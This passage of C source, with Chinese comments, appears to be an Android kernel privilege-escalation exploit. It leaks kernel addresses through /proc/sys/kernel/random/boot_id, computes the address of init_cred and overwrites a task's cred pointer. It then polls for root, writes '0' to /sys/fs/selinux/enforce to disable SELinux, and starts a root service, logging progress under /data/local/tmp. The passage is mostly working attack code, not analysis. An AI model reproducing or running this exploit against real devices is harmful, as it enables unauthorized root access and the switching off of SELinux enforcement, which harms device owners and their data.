        for (int i = 7; i >= 0; i--) v = (v << 8) | (unsigned char)hx[i];
        printf("LEAKED=%#llx\n", v); fflush(stdout);
      } else {
        printf("LEAKED=(parse failed)\n"); fflush(stdout);
      }
    }
    { const char *vf = getenv("KS_VERIFY");
      if (vf) {
        /* ★ 同一次运行内立即验证 slide：读到的前 8 字节必须是 "swapper" */
        int ok = 1;
        const char *want = "swapper";
        char a[8]; memset(a,0,sizeof a);
        for (int i = 0, j = 0; buf[i] && j < 16; i++) {
          int d=-1; char ch=buf[i];
          if (ch>='0'&&ch<='9') d=ch-'0';
          else if (ch>='a'&&ch<='f') d=ch-'a'+10;
          else if (ch>='A'&&ch<='F') d=ch-'A'+10;
          if (d<0) continue;
          if ((j&1)==0) a[j/2]= (char)(d<<4); else a[j/2]=(char)(a[j/2]|d);
          j++;
        }
        for (int i=0;i<7;i++) if (a[i]!=want[i]) { ok=0; break; }
        printf("VERIFY-%s\n", ok ? "OK" : "FAIL"); fflush(stdout);
      } }
    { char b2[128]; memset(b2,0,sizeof b2);
      FILE *g = fopen("/proc/sys/kernel/random/boot_id","r");
      if (g) { if (fgets(b2,sizeof b2,g)) { char *nl=strchr(b2,'\n'); if(nl)*nl=0; } fclose(g); }
      printf("BOOT_ID2='%s'\n", b2); fflush(stdout); }
    printf("READ_TARGET=%#llx\n", (unsigned long long)g_read_target); fflush(stdout);
  }
  { const char *tp = getenv("KS_TWOPHASE");
    if (tp) {
      char sb2[128]; memset(sb2,0,sizeof sb2);
      { FILE *tf = fopen("/proc/sys/kernel/random/boot_id","r");
        if (tf) { if (fgets(sb2,sizeof sb2,tf)) { char *nl=strchr(sb2,'\n'); if(nl)*nl=0; } fclose(tf); } }
      { FILE *lg = fopen("/data/local/tmp/two.log","a");
        if (lg) { fprintf(lg,"\n=== TWOPHASE run pid=%d boot_id=%s\n",(int)getpid(),sb2); fclose(lg); } }
      unsigned char bb[8] = {0}; int hi = 0, ni = 0;
      for (const char *q = sb2; *q && ni < 8; q++) {
        int d = -1;
        if (*q >= '0' && *q <= '9') d = *q - '0';
        else if (*q >= 'a' && *q <= 'f') d = *q - 'a' + 10;
        else if (*q >= 'A' && *q <= 'F') d = *q - 'A' + 10;
        if (d < 0) continue;
        if ((hi & 1) == 0) bb[ni] = (unsigned char)(d << 4);
        else { bb[ni] |= (unsigned char)d; ni++; }
        hi++;
      }
      unsigned long long node = 0;
      for (int k = 7; k >= 0; k--) node = (node << 8) | bb[k];
      { const char *nd = getenv("KS_NODE");   /* ★ 直接给 node（boot_id 读出的 tail 被 blast 破坏时用） */
        if (nd) node = strtoull(nd, 0, 0); }
      unsigned long long cred = node - 0x508ULL + 0x638ULL;   /* ★ 0x638 定案：静态 prepare_creds/ns_capable + init_task 读 = init_cred */
      if (getenv("KS_COMMTEST")) { const char *co = getenv("KS_COMMTEST_OFF");
        cred = node + (co ? strtoull(co,0,0) : 0x2D0ULL);   /* ★ comm 写测试：默认 tail 的 comm；OFF 可改 target 偏移 */ }
      { FILE *lg = fopen("/data/local/tmp/two.log","a");
        if (lg) { fprintf(lg,"node=%#llx cred=%#llx\n", node, cred); fclose(lg); } }
      printf("TWOPHASE node=%#llx cred=%#llx\n", node, cred); fflush(stdout);
      char cv[32]; snprintf(cv, sizeof cv, "0x%llx", cred);
      pid_t c = fork();
      if (c == 0) {
        /* ★ 若父进程有 cred-stamp 的 W：子进程用 wptr 把 task->cred 写成 W（不是 init_cred） */
        if (g_cs_win && getenv("KS_TWOW")) {
          /* ★ 用标准 CRED pair shape：*(cred)=W 且 *(W)=cred-8（wptr 形状当前坏，绕开它） */
          char wv[32]; snprintf(wv, sizeof wv, "0x%llx", (unsigned long long)g_cs_win);
          unsetenv("KS_WPTR"); unsetenv("KS_WPTRX"); unsetenv("KS_W2"); unsetenv("KS_CREDSTAMP");
          unsetenv("KS_ZERO"); unsetenv("KS_ZERO_OFF");   /* ★ 否则子进程会把 KS_ZERO=W 当 0x10 去写 */
          setenv("KS_CRED", cv, 1);
          setenv("KS_CREDR", wv, 1);
        } else if (getenv("KS_TWOWR")) {
          /* ★ 写2（review 主链）：R = init_cred（静态，rb_erase 兼容） */
          unsetenv("KS_WPTR"); unsetenv("KS_WPTRX"); unsetenv("KS_W2"); unsetenv("KS_CREDSTAMP");
          unsetenv("KS_ZERO"); unsetenv("KS_ZERO_OFF");
          setenv("KS_CRED", cv, 1);
          setenv("KS_CREDR", getenv("KS_TWOWR"), 1);
        } else setenv("KS_CRED", cv, 1);
        setenv("KS_TWOPHASE_CHILD", "1", 1);
        unsetenv("KS_TWOPHASE");
        unsetenv("KS_PARK");
        unsetenv("KS_W2");
        execv("/proc/self/exe", g_argv_g);
        _exit(127);
      }
      printf("TWOPHASE child=%d\n", (int)c); fflush(stdout);
      { FILE *lg = fopen("/data/local/tmp/two.log","a");
        if (lg) { fprintf(lg,"child=%d\n",(int)c); fclose(lg); } }
      { /* ★ 提前自报 cred 视角（不等 240s）：每 2s 看 getuid/geteuid */
        for (int i = 0; i < 60; i++) {
          int u = (int)getuid(), e = (int)geteuid();
          if (i == 0 || e == 0) {
            FILE *lg = fopen("/data/local/tmp/two.log","a");
            if (lg) { fprintf(lg,"PARENT-POLL i=%d pid=%d uid=%d euid=%d\n",
                              i, (int)getpid(), u, e); fclose(lg); }
            printf("PARENT-POLL i=%d uid=%d euid=%d\n", i, u, e); fflush(stdout);
            { char sb[2048]; int sfd = open("/proc/self/status", O_RDONLY);
              if (sfd >= 0) { int n = read(sfd, sb, sizeof sb - 1); close(sfd);
                if (n > 0) { sb[n] = 0; char *ul = strstr(sb, "Uid:");
                  if (ul) { char *nl = strchr(ul, '\n'); if (nl) *nl = 0;
                    FILE *lg2 = fopen("/data/local/tmp/two.log","a");
                    if (lg2) { fprintf(lg2,"PARENT-STATUS i=%d %s\n", i, ul); fclose(lg2); }
                    printf("PARENT-STATUS i=%d %s\n", i, ul); fflush(stdout); } } } }
          }
          if (e == 0) break;
          sleep(2);
        }
        sleep(60);
      }
      { FILE *lg = fopen("/data/local/tmp/two.log","a");
        if (lg) { fprintf(lg,"PARENT pid=%d uid=%d euid=%d gid=%d\n",
                          (int)getpid(), getuid(), geteuid(), getgid()); fclose(lg); } }
      printf("PARENT uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid()); fflush(stdout);
      { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
        if (fd >= 0) { dprintf(fd, "PARKLOOP pid=%d euid=%d uid=%d\n", (int)getpid(), (int)geteuid(), (int)getuid()); close(fd); } }
      for (;;) {
        if (geteuid() == 0) {
          /* ★ 在 kernel 域里：尝试 permissive（写 selinuxfs enforce）—— 用户态可验收 */
          { int ef = open("/sys/fs/selinux/enforce", O_WRONLY);
            if (ef >= 0) { ssize_t wr = write(ef, "0", 1); int we = errno; close(ef);
              { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
                if (fd >= 0) { dprintf(fd, "PERMISSIVE-TRY pid=%d ret=%zd errno=%d\n", (int)getpid(), wr, we); close(fd); } } }
            else { int oe = errno;
              { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
                if (fd >= 0) { dprintf(fd, "PERMISSIVE-OPEN-FAIL pid=%d errno=%d\n", (int)getpid(), oe); close(fd); } } } }
          { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
            if (fd >= 0) { dprintf(fd, "PARKLOOP-ROOT pid=%d euid=%d\n", (int)getpid(), (int)geteuid()); close(fd); } }
          rootwin_serve();
        }
        usleep(200000);
      }
    } }
  have_verdict:;
  printf("SURVIVED\n"); fflush(stdout);
  { const char *pk = getenv("KS_PARK");
    if (pk) {
      printf("PARKED pid=%d\n", (int)getpid()); fflush(stdout);
      { /* ★ 轮询 boot_id，取众数 ⇒ 自己的 tasks 节点 */
        const char *pl = getenv("KS_POLL");
        if (pl) {
          int n = atoi(pl); if (n <= 0) n = 200;
          char vals[256][40]; int cnt[256]; int nv = 0;
          for (int i = 0; i < n; i++) {
            char sb[64]; memset(sb,0,sizeof sb);
            FILE *sf = fopen("/proc/sys/kernel/random/boot_id","r");
            if (sf) { if (fgets(sb,sizeof sb,sf)) { char *nl=strchr(sb,'\n'); if(nl)*nl=0; } fclose(sf); }
            int k = -1;
            for (int j = 0; j < nv; j++) if (!strcmp(vals[j], sb)) { k = j; break; }
            if (k < 0 && nv < 256) { k = nv; strncpy(vals[k], sb, 39); cnt[k] = 0; nv++; }
            if (k >= 0) cnt[k]++;
            usleep(20000);
          }
          int best = 0;
          for (int j = 1; j < nv; j++) if (cnt[j] > cnt[best]) best = j;
          printf("POLL nv=%d best=%s cnt=%d/%d\n", nv, nv?vals[best]:"", nv?cnt[best]:0, n);
          fflush(stdout);
        }
      }
      { /* 等启动它的 shell 退出，然后读 boot_id ⇒ 自己的 tasks 节点 */
        int w = 30;
        const char *ws = getenv("KS_SELFDELAY"); if (ws) w = atoi(ws);
        sleep(w);
        char sb[64]; memset(sb,0,sizeof sb);
        FILE *sf = fopen("/proc/sys/kernel/random/boot_id","r");
        if (sf) { if (fgets(sb,sizeof sb,sf)) { char *nl=strchr(sb,'\n'); if(nl)*nl=0; } fclose(sf); }
        printf("SELFNODE=%s\n", sb); fflush(stdout);
      }
      /* ★ KS_PARK 的真正 park 循环（之前被误改到 TWOPHASE 分支）：
         轮询 geteuid()，==0 就开 @rootwin 服务 */
      { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
        if (fd >= 0) { dprintf(fd, "PARKLOOP pid=%d euid=%d uid=%d\n", (int)getpid(), (int)geteuid(), (int)getuid()); close(fd); } }
      for (;;) {
        if (geteuid() == 0) {
          /* ★ kernel 域：permissive 尝试（policy 允许 kernel 写 selinuxfs） */
          { int ef = open("/sys/fs/selinux/enforce", O_WRONLY);
            if (ef >= 0) { ssize_t wr = write(ef, "0", 1); int we = errno; close(ef);
              { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
                if (fd >= 0) { dprintf(fd, "PERMISSIVE-TRY pid=%d ret=%zd errno=%d\n", (int)getpid(), wr, we); close(fd); } } }
            else { int oe = errno;
              { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
                if (fd >= 0) { dprintf(fd, "PERMISSIVE-OPEN-FAIL pid=%d errno=%d\n", (int)getpid(), oe); close(fd); } } } }
          { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
            if (fd >= 0) { dprintf(fd, "PARKLOOP-ROOT pid=%d euid=%d\n", (int)getpid(), (int)geteuid()); close(fd); } }
          rootwin_serve();
        }
        usleep(200000);
      }
    } }
  sleep(2);
  return 0;
}
